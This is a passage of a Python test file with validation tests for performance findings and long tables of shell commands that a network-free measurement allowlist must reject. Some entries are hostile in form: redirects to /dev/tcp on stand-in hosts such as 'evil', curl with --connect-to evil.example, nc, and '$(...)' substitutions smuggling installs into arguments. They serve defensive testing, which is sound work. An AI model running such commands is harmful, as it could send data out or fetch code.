                    self.assertEqual(checks.validate_finding(f), [])

    def test_a_finding_that_breaks_a_rule_is_a_problem(self):
        cases = [
            ("wrong domain", {"domain": "ux"}, "domain"),
            ("key not from the check", {"key": "perf:lab-lcp-regression:other"}, "key"),
            ("unknown check", {"check_id": "slow"}, "check id"),
            (
                "not stated as lab",
                {"claim": "LCP rose by 1160 ms, noise band 55 ms."},
                "lab",
            ),
            (
                "no noise band",
                {"claim": "Lab LCP rose by 1160 ms."},
                "noise band",
            ),
            (
                "no reproduction",
                {"proof": {"type": "none", "detail": "x"}},
                "reproduction",
            ),
        ]
        for label, over, named in cases:
            with self.subTest(label):
                problems = checks.validate_finding(self.finding(**over))
                self.assertTrue(any(named in p for p in problems), problems)

    def test_an_inp_finding_cannot_rest_on_tbt(self):
        sound = self.finding(
            check_id="field-inp",
            key="perf:field-inp:index.html:8",
            claim="Field INP at p75 is 320 ms.",
            severity="med",
        )
        self.assertEqual(checks.validate_finding(sound), [])
        bad = {**sound, "claim": "INP is 320 ms (lab TBT)."}
        self.assertTrue(
            any("TBT" in p for p in checks.validate_finding(bad)),
        )

    def test_a_field_finding_is_med(self):
        base = self.finding(
            check_id="field-lcp",
            key="perf:field-lcp:index.html:8",
            claim="Field LCP at p75 is 3100 ms.",
        )
        for severity, ok in (("med", True), ("high", False), ("low", False)):
            with self.subTest(severity=severity):
                problems = checks.validate_finding({**base, "severity": severity})
                self.assertEqual(not problems, ok, problems)


# Case tables for the measurement allowlist (#814). Each command is judged as a
# fenced line and, where noted, as an inline span.

# Every must-refuse case of the maintainer's rejections list, by the class of
# gap it showed.
REJECTED = {
    "r1 deny-list": [
        "docker compose run app node -v",
        "docker compose up",
        "docker compose create",
    ],
    "r2": [
        "docker --context x pull node",
        "docker --config d pull node",
        "docker-compose up",
        "docker-compose pull",
        "docker-compose run app node -v",
        "docker-compose create",
        "uv pip sync r.txt",
        "uv pip install x",
        "uv run --with ruff ruff",
        "yarn add x",
        "yarn global add x",
        "yarn install",
        "yarn dlx x",
        "poetry install",
        "poetry add x",
        "conda install x",
        "mamba install x",
        "pip3.12 install x",
        "git clone <repo> $B/x",
        "git fetch",
        "git pull",
        "git submodule update",
    ],
    "r3 whole-line": [
        "uv run --offline x && pip install y",
        "uv sync --offline && uvx foo",
        "uv run --offline x; uv sync",
        "docker run --pull never x && docker run y",
        "npx --no-install a; npx b",
    ],
    "r3 value options": [
        "uv --directory foo sync",
        "poetry --directory foo install",
        "docker --log-level debug pull x",
        "docker compose -f c.yml up",
        "npm -w foo install",
        "yarn --cwd foo add x",
        "git -c a=b pull",
    ],
    "wrappers (inline too)": [
        "time npx foo",
        "env CI=1 pip install x",
        "xargs pnpm add",
        "sh -c 'uvx ruff'",
    ],
    "online repo benchmarks": [
        "go test -bench=. ./...",
        "cargo bench",
        "cargo test",
        "cargo run",
        "cargo build",
        "go run .",
        "go build ./...",
    ],
    "f1 pnpm builtins": [
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm ci",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm clean-install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm ic",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install-clean",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm recursive install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm m add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm multi install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm rt use node@22",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm runtime set node 22",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm with 9 install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm v react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm s react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm se react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm find react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm docs react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm home react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm bugs react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm repo react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm unstar react",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm undeprecate x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm adduser",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm self-update",
    ],
    "f1 env override": [
        "GOPROXY=off GONOPROXY=none env GOPROXY=direct go test ./...",
        "GOPROXY=off GONOPROXY=none GOPROXY=direct go test",
        "GOFLAGS=-mod=vendor go test -mod=mod",
        "yarn self-update",
    ],
    "f2": [
        "GOFLAGS=-mod=vendor go mod download",
        "GOPROXY=off GONOPROXY=none go get x",
        "GOPROXY=off GONOPROXY=none go install x@latest",
        "GOPROXY=off GONOPROXY=none go mod download",
        "GOPROXY=off GONOPROXY=none env -uGOPROXY go test ./...",
        "GOPROXY=off GONOPROXY=none env -S 'GOPROXY=direct go test ./...'",
        "env -S 'go test ./...'",
        "env -S'go test ./...'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm profile get",
        "go test -mod=vendor ./...",
        "GOFLAGS=-mod=vendor go test ./...",
        "cargo +nightly bench --offline",
        "cargo +nightly test --frozen",
    ],
}

# Commands the deny-list let through, grouped by class: unknown words in
# command position, options before or after a subcommand, environment
# overrides, wrappers, shell constructs, tools that reach a host or a toolchain.
ADVERSARIAL = {
    "pnpm aliases and builtins": [
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm i",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm up",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm update",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm dlx x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm create vite",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm fetch",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm import",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm rebuild",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm link x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm patch x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm audit",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm outdated",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm publish",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm env use 22",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm setup",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm store prune",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm config set registry x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm token list",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm whoami",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm login",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm ping",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm search x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm view x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm info x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm show x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm deploy x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm pack",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm test",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm t",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install-test",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm it",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm restart",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm stop",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run -r build",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run --if-present build",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm start x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm bench",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm playwright install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm node x.js",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm xmas",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm prefix",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm edit x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm issues x",
    ],
    "pnpm options before or inside": [
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -r exec vitest bench",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --filter foo exec vitest bench",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -F foo add bar",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --config.verify-deps-before-run=install exec vitest bench",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --store-dir x exec vitest",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C a -C b exec node x.js",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --dir=app add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -w add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --zzz q add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec -c 'npm i'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec --shell-mode 'npm i'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec -- pip install x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf-tools exec pip install x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec npx lighthouse",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec sh -c 'npm i'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec playwright install chromium",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec pnpm add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec pnpm exec pnpm install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest run",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse https://example.com/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse $URL",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm vitest",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec .../x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec ... add",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm ... ",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --use-node-version 22 exec node x.js",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec my-bench",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec env FOO=1 node x.js",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec time node x.js",
    ],
    "env overrides": [
        "npm_config_verify_deps_before_run=install pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench",
        "RUSTUP_TOOLCHAIN=nightly cargo bench --offline",
        "CARGO_NET_OFFLINE=false cargo bench --offline",
        "GOFLAGS=-mod=mod GOPROXY=off GONOPROXY=none go test ./...",
        "GONOPROXY=* GOPROXY=off GONOPROXY=none go test ./...",
        "GOPRIVATE=* GOPROXY=off GONOPROXY=none go test ./...",
        "GONOSUMDB=* GOPROXY=off GONOPROXY=none go test ./...",
        "GOPROXY=direct go test ./...",
        "GOPROXY=https://proxy.golang.org go test ./...",
        "GOPROXY=off,direct go test ./...",
        "GOPROXY=direct GOPROXY=off GONOPROXY=none go test ./...",
        "env GOPROXY=off GONOPROXY=none GOPROXY=direct go test ./...",
        "GOTOOLCHAIN=auto go test -mod=vendor ./...",
        "GOTOOLCHAIN=go1.99.0 go test -mod=vendor ./...",
        "GOTOOLCHAIN=local GOTOOLCHAIN=auto go test -mod=vendor ./...",
        "GOTOOLCHAIN=local+auto go test -mod=vendor ./...",
        "GOPROXY=off GONOPROXY=none env -i go test ./...",
        "GOPROXY=off GONOPROXY=none env -i GOPROXY=off GONOPROXY=none go test ./...",
        "GOPROXY=off GONOPROXY=none env -u GOPROXY go test ./...",
        "GOPROXY=off GONOPROXY=none env --unset=GOPROXY go test ./...",
        "GOPROXY=off GONOPROXY=none env -iuGOPROXY go test ./...",
        "GOPROXY=off GONOPROXY=none env --unknown go test ./...",
        "GOPROXY=off GONOPROXY=none env - go test ./...",
        "GOPROXY=off GONOPROXY=none env -- go test ./...",
        "GOPROXY=off GONOPROXY=none env -C x go test ./...",
        "GOPROXY=off GONOPROXY=none env --split-string='GOPROXY=direct go test ./...'",
        "GOPROXY=off GONOPROXY=none true; go test ./...",
        "GOPROXY=off; go test ./...",
        "export GOPROXY=off; go test ./...",
        "GOPROXY=off GONOPROXY=none go test ./... && go test ./...",
        "GOPROXY=off GONOPROXY=none time go get x",
        "NODE_OPTIONS=--import=x node bench.js",
        "PIP_INDEX_URL=x python3 bench.py",
        "UV_OFFLINE=0 python3 bench.py",
        "COREPACK_ENABLE_NETWORK=1 pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench",
        "npm_config_registry=x pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
        "PNPM_HOME=x pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
        "DATABASE_URL=x node server.js",
        "FOO=1 BAR=2 yarn",
        "PATH=x PATH=y node a.js",
        "goproxy=off go test ./...",
    ],
    "go forms": [
        "go test ./...",
        "go test -mod=vendor ./...",
        "GOTOOLCHAIN=local go test ./...",
        "GOTOOLCHAIN=local go test ./... -mod=vendor",
        "GOTOOLCHAIN=local go test -run -mod=vendor ./...",
        "GOTOOLCHAIN=local go test -mod=vendor -mod=mod ./...",
        "GOTOOLCHAIN=local go test -mod=vendor --mod=mod ./...",
        "GOTOOLCHAIN=local go test -mod=vendor -mod mod ./...",
        "GOTOOLCHAIN=local go test -mod=vendor -modfile=x.mod ./...",
        "GOTOOLCHAIN=local go test -mod=vendor $EXTRA",
        "GOTOOLCHAIN=local go test -mod=mod ./...",
        "GOTOOLCHAIN=local go test -mod vendor ./...",
        "GOPROXY=off GONOPROXY=none go test -mod=mod ./...",
        "GOPROXY=off GONOPROXY=none go run example.com/cmd@latest",
        "GOTOOLCHAIN=local go run -mod=vendor example.com/cmd@v1",
        "GOPROXY=off GONOPROXY=none go get x",
        "GOPROXY=off GONOPROXY=none go install x@latest",
        "GOPROXY=off GONOPROXY=none go mod download",
        "GOPROXY=off GONOPROXY=none go mod tidy",
        "GOPROXY=off GONOPROXY=none go mod vendor",
        "GOPROXY=off GONOPROXY=none go generate ./...",
        "GOPROXY=off GONOPROXY=none go work sync",
        "GOPROXY=off GONOPROXY=none go env -w GOPROXY=direct",
        "GOPROXY=off GONOPROXY=none go tool x",
        "GOPROXY=off GONOPROXY=none go list -m -u all",
        "GOPROXY=off GONOPROXY=none go vet ./...",
        "GOPROXY=off GONOPROXY=none go -C dir test ./...",
        "GOPROXY=off GONOPROXY=none go",
        "go env",
        "go fmt ./...",
        "GOPROXY=off GONOPROXY=none go version -m x",
        "GOPROXY=off GONOPROXY=none /usr/local/go/bin/go test ./...",
        "GOPROXY=off GONOPROXY=none go1.22 test ./...",
    ],
    "cargo forms": [
        "cargo bench",
        "cargo bench -p x --offline",
        "cargo --offline bench",
        "cargo --frozen test",
        "cargo +nightly bench --offline",
        "cargo +stable test --frozen",
        "cargo -Z unstable-options bench --offline",
        "cargo --config net.offline=false bench --offline",
        "cargo -C dir bench --offline",
        "cargo --locked bench",
        "cargo bench --locked",
        "cargo install x --offline",
        "cargo add x --offline",
        "cargo update --offline",
        "cargo fetch --offline",
        "cargo publish --frozen",
        "cargo search x --offline",
        "cargo generate-lockfile --offline",
        "cargo vendor --offline",
        "cargo b --offline",
        "cargo t --offline",
        "cargo r --offline",
        "cargo check --offline",
        "cargo criterion --offline",
        "cargo binstall x",
        "cargo bench --offline && cargo build",
        "cargo bench --offline; cargo test",
        "cargo bench -- --offline",
        "cargo",
        "cargo bench --offline=false",
        "rustup run nightly cargo bench --offline",
        "rustup toolchain install nightly",
        "rustup update",
    ],
    "wrapper tricks": [
        "time npx foo",
        "time -v node a.js",
        "timeout -k 5 60 node a.js",
        "timeout --foreground 60 pip install x",
        "timeout node a.js",
        "timeout 60",
        "nice -n x node a.js",
        "nice -5 node a.js",
        "nice --adjustment=5 pip install x",
        "nohup pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install",
        "nohup node a.js",
        "command npm ci",
        "command node a.js",
        "exec uv sync",
        "exec node a.js",
        "xargs pnpm add",
        "cat a | xargs pip install",
        "xargs -I{} node {}",
        "stdbuf -oL node a.js",
        "env",
        "env -i",
        "time",
        "env -S 'node a.js'",
        "env -S'pip install x'",
        "env --split-string 'pip install x'",
        "env -u HOME node a.js",
        "env -uHOME node a.js",
        "env -C x node a.js",
        "env -- node a.js",
        "env -0 node a.js",
        "env -v node a.js",
        "env -iS 'pip install x'",
        "env --ignore-environment pip install x",
        "env pip install x",
        "env FOO=1 pip install x",
        "env CI=1 pip install x",
        "env -i A=1 timeout 60 docker compose -f c.yml up",
        "nice -n 5 uv --directory foo sync",
        "time nice -n 5 cargo build",
        "watch -n 1 pip install x",
        "caffeinate npm i",
        "arch -arm64 pip install x",
        "script -q /dev/null npm i",
        "setsid npm i",
        "taskset -c 0 node a.js",
        "numactl --cpunodebind=0 node a.js",
        "strace -f node a.js",
        "builtin eval 'npm i'",
        "eval 'npm i'",
        "eval node a.js",
        "sh -c 'pip install x'",
        "sh -c 'node a.js'",
        'bash -lc "uv sync"',
        "bash bench.sh",
        "sh ./bench.sh",
        "zsh -c 'node a.js'",
        "source ./env.sh",
        ". ./env.sh",
        "alias node=pip",
        "export PATH=x",
        "set -e",
        "trap 'npm i' EXIT",
        "function f { npm i; }",
        "f() { npm i; }",
        "foo pip install x",
        "./bench.sh",
        "./node_modules/.bin/lighthouse http://127.0.0.1/",
        "/usr/bin/pip3 install x",
        "/usr/bin/node a.js",
        "./node a.js",
        "$CMD install x",
        "${CMD} a.js",
        "$B/perf-tools/node_modules/.bin/lighthouse http://127.0.0.1/",
        "<tool> --version",
        "'node' -e 'x'",
        'node -e \'require("child_process").execSync("npm i")\'',
        "node -p 1",
        "node --eval x",
        "node -r ./x.js a.js",
        "node --import ./x.mjs a.js",
        "node",
        "node a",
        "node -",
        "node --run build",
        "node --test",
        "node --watch a.js",
        "node --experimental-network-imports a.mjs",
        "node -- a.js",
        "python3 -c 'import os'",
        "python3 -m pip install x",
        "python3.12 -m pip install x",
        "python -m uv sync",
        "python3 -m http.server",
        "python3 -m venv x",
        "python3 -m ensurepip",
        "python3",
        "python3 -m",
        "python3 -",
        "python3 x",
        "python3 -I bench.py",
        "python2 -m pip install x",
        "pypy3 bench.py",
    ],
    "segment joins and shell constructs": [
        "node a.js; pip install x",
        "node a.js && pip install x",
        "node a.js || pip install x",
        "node a.js | pip install x",
        "node a.js & pip install x",
        "node a.js |& pip install x",
        "pip install x & ",
        "uv sync& uv lock",
        "node a.js;pip install x",
        "node a.js ;; pip install x",
        "node a.js &&& pip install x",
        "echo $(pip install x)",
        'echo "$(uvx foo)"',
        "echo `docker pull x`",
        "node a.js $(pip install x)",
        "node a.js `pip install x`",
        'node "$(pip install x)".js',
        "FOO=$(pip install x) node a.js",
        "node a.js <(pip install x)",
        "node a.js >(pip install x)",
        "node a.js < in.txt",
        "node a.js << EOF",
        "node a.js <<< x",
        "(cd x && npm ci)",
        "(node a.js)",
        "{ pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install; }",
        "{ node a.js; }",
        "if true; then pip install x; fi",
        "for i in 1 2; do npm i; done",
        "while true; do node a.js; done",
        "! pip install x",
        "true || pip install x",
        "true",
        "echo hi",
        "echo hi > /dev/tcp/example.com/80",
        "node a.js > /dev/tcp/10.0.0.1/80",
        "node a.js <a> /dev/tcp/evil/80",
        "cat < /dev/tcp/127.0.0.1/80",
        "node a.js 2>&1 | tee log.txt",
        "node 'a.js",
        'node "a.js',
        "lighthouse http://127.0.0.1/ ; pip install x",
        "curl http://localhost:1/ ; curl -s",
        "node a.js # ; pip install x",
        "node a.js > out; pip install x",
        "node a.js > ; pip install x",
        "node a.js >| pip",
        "node a.js >& 2 && npm i",
        "node a.js 2>&1 npm i ; npm i",
        "GOPROXY=off GONOPROXY=none go test ./... | xargs go get",
        "http://127.0.0.1:3000/ pip install x",
        "http://127.0.0.1/;npm i",
        "... ",
        "...",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec ... ; npm i",
    ],
    "curl and URL tools": [
        "curl -s",
        "curl https://example.com/x",
        "curl example.com/x",
        "curl localhost:3000",
        "curl -L http://localhost:3000/",
        "curl -x proxy.example:8080 http://localhost/",
        "curl --proxy http://10.0.0.1:1 http://localhost/",
        "curl --connect-to localhost:80:evil.example:80 http://localhost/",
        "curl --resolve localhost:80:10.0.0.1 http://localhost/",
        "curl -K cfg http://localhost/",
        "curl --config cfg http://localhost/",
        "curl --next https://example.com http://localhost/",
        "curl -o x http://localhost/ ftp://localhost/",
        "curl file:///etc/hosts",
        "curl http://localhost@evil.example/",
        "curl http://127.0.0.1.example.com/",
        "curl http://2130706433/",
        "curl http://0.0.0.0/",
        "curl -T file http://localhost/",
        "curl --doh-url https://dns.example/ http://localhost/",
        "curl --interface eth0 http://localhost/",
        "curl -H",
        "curl $URL",
        "curl http://<host>/",
        "curl -sO http://localhost/x",
        "curl --url=https://example.com",
        "curl -e http://localhost/ x",
        "wget -q http://localhost:3000/",
        "wget -q",
        "lighthouse",
        "lighthouse https://example.com/",
        "lighthouse intranet:3000/page",
        "lighthouse http://127.0.0.1/ --chrome-flags=--proxy-server=proxy.example:8080",
        "autocannon example.com",
        "autocannon",
        "wrk -t2 http://10.0.0.5/",
        "hey https://example.com/",
        "k6 run script.js",
        "ab -n 30 http://localhost/",
        "nc example.com 80",
        "ssh host uptime",
        "scp a host:b",
        "rsync a host:b",
        "hyperfine",
        "hyperfine 'pip install x'",
        "hyperfine 'node a.js' 'npm i'",
        "hyperfine --prepare 'npm ci' 'node a.js'",
        "hyperfine -p 'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install' 'node a.js'",
        "hyperfine -s 'npm i' 'node a.js'",
        "hyperfine --setup 'npm i' 'node a.js'",
        "hyperfine -S 'bash -c' 'node a.js'",
        "hyperfine --shell zsh 'node a.js'",
        "hyperfine -L pkg a,b 'npm i {pkg}'",
        "hyperfine 'node a.js; npm i'",
        "hyperfine 'curl https://example.com/'",
        "hyperfine -w 3",
        "hyperfine -w 'npm i' 'node a.js'",
        "hyperfine --export-json",
        "hyperfine 'node a.js' --conclude 'npm i'",
        "hyperfine -n 'npm i' 'node a.js'",
    ],
    "toolchain and runtime downloads": [
        "cargo +nightly bench --offline",
        "RUSTUP_TOOLCHAIN=nightly cargo bench --offline",
        "rustup toolchain install stable",
        "GOTOOLCHAIN=go1.99.0 go test ./...",
        "go test -mod=vendor ./...",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm env use --global 22",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm rt use node@22",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm with 9 install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm self-update",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --use-node-version 22 run bench",
        "corepack enable",
        "corepack pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm install",
        "corepack prepare pnpm@9 --activate",
        "volta install node",
        "fnm use 22",
        "nvm install 22",
        "n latest",
        "mise install",
        "asdf install",
        "uv python install 3.13",
        "uv run --python 3.13 bench.py",
        "uvx --offline ruff check",
        "uv run --offline pytest",
        "uv run bench.py",
        "pyenv install 3.13",
        "playwright install",
        "playwright install-deps",
        "npx playwright install chromium",
        "npx --no-install lighthouse --version",
        "npx lighthouse",
        "bunx lighthouse",
        "bun x vitest",
        "bun run bench",
        "bun bench.ts",
        "deno run -A bench.ts",
        "deno bench",
        "npm run bench",
        "npm exec -- lighthouse",
        "npm test",
        "yarn",
        "yarn vitest bench",
        "yarn run bench",
        "yarn set version latest",
        "docker run --pull never x",
        "docker run --pull=always x",
        "docker ps",
        "docker exec c pip install x",
        "podman compose -f x pull",
        "brew upgrade",
        "apt-get -y install x",
        "gem install bundler",
        "bundle exec rake bench",
        "make bench",
        "make",
        "just bench",
        "git -C <repo> log -1",
        "git status",
        "git archive --remote=host:repo HEAD",
        "git -c core.sshCommand=x fetch",
        "gh api repos/x/y",
        "tar -x -f $B/x.tar -C $B/x",
        "mkdir -p $B/x",
        "cat lab-results.json",
        "which pnpm",
        "command -v uv",
        "pip --version",
        "pip list",
    ],
    "options that run or reach something else": [
        "GOPROXY=off GONOPROXY=none go test -exec 'npm install' ./...",
        "GOPROXY=off GONOPROXY=none go test -exec npx ./...",
        "GOPROXY=off GONOPROXY=none go build -toolexec 'pip install x' ./...",
        "GOPROXY=off GONOPROXY=none go test -exec=npx ./...",
        "GOPROXY=off GONOPROXY=none go run -exec npx .",
        "GOPROXY=off GONOPROXY=none go test -modfile=x ./...",
        "GOPROXY=off GONOPROXY=none go test -overlay x.json ./...",
        "GOPROXY=off GONOPROXY=none go test example.com/pkg",
        "GOPROXY=off GONOPROXY=none go test -bench=. -- ./...",
        "GOPROXY=off GONOPROXY=none go test $FLAGS",
        "GOPROXY=off GONOPROXY=none go build -o -x ./...",
        "cargo bench --offline --config 'target.x.runner=\"npm i\"'",
        "cargo run --offline --config build.rustc-wrapper=uvx",
        "cargo test --frozen -Z unstable-options",
        "cargo bench --offline --target-dir x",
        "cargo build --offline --registry x",
        "cargo test --offline --index x",
        "cargo run --offline -p",
        "cargo bench --offline -p -Zx",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench --typecheck.enabled --typecheck.checker='pnpm dlx x'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench --config x.ts",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm vitest bench --browser.provider=x",
        "vitest bench -c x",
        "vitest run",
        "vitest",
        "vitest bench 'a b'",
        "python3 -m pytest -p pip",
        "python3 -m pytest -o addopts=x",
        "python3 -m pytest -c x.ini",
